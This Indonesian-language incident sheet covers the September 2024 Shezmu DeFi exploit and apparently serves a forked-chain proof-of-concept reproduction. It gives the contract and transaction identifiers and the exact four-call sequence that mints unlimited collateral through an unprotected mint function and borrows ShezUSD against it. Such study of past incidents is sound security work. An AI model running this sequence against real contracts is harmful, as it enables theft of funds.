# Shezmu (2024-09) — data insiden

- Kerugian: ~4,9 juta USD.
- Token agunan rentan: `0x641249dB01d5C9a04d1A223765fFd15f95167924` (ShezmuCollateralToken).
  `mint(address,uint256)` tanpa access control.
- Vault yang memakai token itu sebagai jaminan: `0x75a04A1FeE9e6f26385ab1287B20ebdCbdabe478`.
- Token hasil pinjaman: ShezUSD `0xD60EeA80C83779a8A5BFCDAc1F3323548e6BB62d`.
- Tx serangan: `0x39328ea4377a8887d3f6ce91b2f4c6b19a851e2fc5163e2f83bbc2fc136d0c71`.
- Blok tx: 20.794.865 → blok fork 20.794.864.
- PoC: `src/test/2024-09/Shezmu_exp.sol`, sha256 `9dbc105d0975497c1369e666f082c9fa0e29aad90c511514a4b73fab699ff246`.

Urutan panggilan (4 langkah, tanpa pinjaman):

1. `collateral.mint(address(this), type(uint128).max - 1)`
2. `collateral.approve(vault, type(uint256).max)`
3. `vault.addCollateral(amount)`
4. `vault.borrow(99999159998000000000000000000)` lalu `transfer` ke penyerang.

Hasil terukur: saldo ShezUSD penyerang 0 → 98.999.168.398,02. Kontrak token tidak ada sebelum
blok ~20,6 juta, sehingga fork 20.600.000 gagal di `setUp` (`Contract … does not exist on active fork`).
